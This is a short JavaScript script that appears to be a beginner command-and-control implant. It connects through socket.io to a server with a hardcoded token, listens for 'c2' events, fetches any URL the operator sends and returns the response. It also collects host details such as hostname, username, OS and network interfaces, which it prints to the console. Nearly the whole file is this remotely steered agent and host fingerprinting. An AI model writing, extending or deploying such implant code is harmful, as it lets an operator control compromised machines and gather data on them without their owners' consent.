import axios from 'npm:axios';

import { io } from "https://esm.sh/socket.io-client@4.6.1";
import os from "node:os";




const socket = io("http://localhost:3000", {
    path: "/socket.io",
    auth: { clientId: "client-123", token: "CLIENT_SECRET_TOKEN" }
});

socket.on("connect", () => {
    console.log("Connected:", socket.id);
});

socket.on("hello", (msg) => {
    console.log("Message from server:", msg);
});

socket.on("reply", (msg) => {
    console.log("Reply from server:", msg)
})

socket.on("c2", async (command) => {
    console.log("Получена команда:", command)

    const { data } = await axios.get(command.payload)
    socket.emit("command_result", {
        result: data
    })
})
const info = {
    hostname: os.hostname(),
    username: os.userInfo().username,
    platform: os.platform(),
    release: os.release(),
    arch: os.arch(),
    uptime: os.uptime(),
    cpu: os.cpus()[0].model,
    cpuCores: os.cpus().length,
    totalMem: (os.totalmem() / 1024 / 1024 / 1024).toFixed(2) + " GB",
    freeMem: (os.freemem() / 1024 / 1024 / 1024).toFixed(2) + " GB",
    network: os.networkInterfaces()
}

console.log(info)